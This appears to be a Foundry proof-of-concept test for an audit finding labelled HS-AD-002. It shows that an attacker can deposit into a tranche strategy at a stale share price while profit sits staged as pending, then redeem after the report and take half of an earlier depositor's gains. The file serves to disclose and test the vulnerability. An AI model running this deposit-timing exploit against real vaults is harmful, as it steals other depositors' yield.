// SPDX-License-Identifier: AGPL-3.0
pragma solidity ^0.8.18;

import "forge-std/Test.sol";

import {ERC20} from "@openzeppelin/contracts/token/ERC20/ERC20.sol";
import {TokenizedStrategy} from "@tokenized-strategy/TokenizedStrategy.sol";
import {IStrategy} from "@tokenized-strategy/interfaces/IStrategy.sol";

import {Authorizer} from "../../src/periphery/Authorizer.sol";
import {Hook} from "../../src/Hook.sol";
import {TrancheController} from "../../src/TrancheController.sol";
import {TrancheStrategy} from "../../src/TrancheStrategy.sol";

contract MockFactory {
    function protocol_fee_config() external pure returns (uint16, address) {
        return (0, address(0));
    }
}

contract MockAsset is ERC20 {
    constructor() ERC20("Mock USD", "mUSD") {}

    function mint(address to, uint256 amount) external {
        _mint(to, amount);
    }
}

contract MockMainVault {
    MockAsset public immutable asset;
    uint256 public totalSupply;
    mapping(address => uint256) public balanceOf;

    constructor(MockAsset _asset) {
        asset = _asset;
    }

    function totalAssets() public view returns (uint256) {
        return asset.balanceOf(address(this));
    }

    function convertToAssets(uint256 shares) public view returns (uint256) {
        uint256 supply = totalSupply;
        if (supply == 0) return shares;
        return (shares * totalAssets()) / supply;
    }

    function maxRedeem(address owner) external view returns (uint256) {
        return balanceOf[owner];
    }

    function previewWithdraw(uint256 assets) external view returns (uint256) {
        uint256 supply = totalSupply;
        uint256 total = totalAssets();
        if (supply == 0 || total == 0) return assets;
        return (assets * supply + total - 1) / total;
    }

    function deposit(uint256 assets, address receiver) external returns (uint256 shares) {
        uint256 supply = totalSupply;
        uint256 total = totalAssets();
        shares = supply == 0 ? assets : (assets * supply) / total;
        require(shares > 0, "zero shares");

        asset.transferFrom(msg.sender, address(this), assets);
        totalSupply = supply + shares;
        balanceOf[receiver] += shares;
    }

    function redeem(uint256 shares, address receiver, address owner) external returns (uint256 assets) {
        require(msg.sender == owner, "!owner");
        assets = convertToAssets(shares);
        balanceOf[owner] -= shares;
        totalSupply -= shares;
        asset.transfer(receiver, assets);
    }

    function addProfit(uint256 assets) external {
        asset.mint(address(this), assets);
    }
}

contract HSAD002PoC is Test {
    address internal constant TOKENIZED_STRATEGY_ADDRESS = 0x2e234DAe75C793f67A35089C9d99245E1C58470b;
    uint256 internal constant MAX_BPS = 10_000;

    address internal governance = address(0xA1);
    address internal management = address(0xA3);
    address internal keeper = address(0xA2);
    address internal incumbent = address(0xB1);
    address internal attacker = address(0xB4);

    MockAsset internal asset;
    MockMainVault internal mainVault;
    Authorizer internal authorizer;
    TrancheController internal controller;
    Hook internal hook;
    TrancheStrategy internal tranche;

    function setUp() public {
        asset = new MockAsset();

        new MockFactory();
        MockFactory factory = new MockFactory();
        TokenizedStrategy implementation = new TokenizedStrategy(address(factory));
        vm.etch(TOKENIZED_STRATEGY_ADDRESS, address(implementation).code);

        mainVault = new MockMainVault(asset);
        authorizer = new Authorizer(governance, management);
        controller = new TrancheController(address(asset), address(mainVault), address(authorizer));
        hook = new Hook(address(authorizer), address(controller));
        tranche = new TrancheStrategy(address(asset), "Yield Tranche", address(controller), address(hook), governance);

        vm.prank(governance);
        controller.registerTranche(address(tranche), 0, uint16(MAX_BPS));

        vm.startPrank(management);
        authorizer.grantRole(authorizer.KEEPER_ROLE(), keeper);
        hook.setDepositLimit(address(tranche), type(uint256).max);
        hook.setDepositRateLimit(address(tranche), type(uint128).max);
        hook.setWithdrawRateLimit(address(tranche), type(uint128).max);
        hook.setDepositLimit(address(mainVault), type(uint256).max);
        hook.setDepositRateLimit(address(mainVault), type(uint128).max);
        hook.setWithdrawRateLimit(address(mainVault), type(uint128).max);
        vm.stopPrank();

        IStrategy strategy = IStrategy(address(tranche));
        strategy.setKeeper(keeper);
        strategy.setPerformanceFee(0);
        strategy.setProfitMaxUnlockTime(0);
        tranche.setOpen(true);
    }

    function test_exploit_HS_AD_002() public {
        _deposit(incumbent, 100e18);

        mainVault.addProfit(100e18);

        vm.prank(keeper);
        controller.settle();

        assertEq(controller.liveAssets(address(tranche)), 100e18, "pending excluded from pricing NAV");
        assertEq(controller.pendingExcess(address(tranche)), 100e18, "profit staged as pendingExcess");

        _deposit(attacker, 100e18);

        uint256 attackerShares = ERC20(address(tranche)).balanceOf(attacker);
        assertEq(attackerShares, 100e18, "late deposit minted at stale 1:1 PPS");
        assertEq(controller.pendingExcess(address(tranche)), 100e18, "pending still tranche-level");

        vm.prank(keeper);
        IStrategy(address(tranche)).report();

        assertEq(controller.pendingExcess(address(tranche)), 0, "pending realized");
        assertEq(controller.liveAssets(address(tranche)), 300e18, "realized into current supply baseline");

        uint256 beforeRedeem = asset.balanceOf(attacker);
        vm.prank(attacker);
        uint256 redeemed = IStrategy(address(tranche)).redeem(attackerShares, attacker, attacker);
        uint256 profit = asset.balanceOf(attacker) - beforeRedeem - 100e18;

        assertEq(redeemed, 150e18, "attacker withdraws share of pre-deposit profit");
        assertEq(profit, 50e18, "captured half the staged profit");
    }

    function _deposit(address user, uint256 amount) internal {
        asset.mint(user, amount);
        vm.startPrank(user);
        asset.approve(address(tranche), amount);
        IStrategy(address(tranche)).deposit(amount, user);
        vm.stopPrank();
    }
}
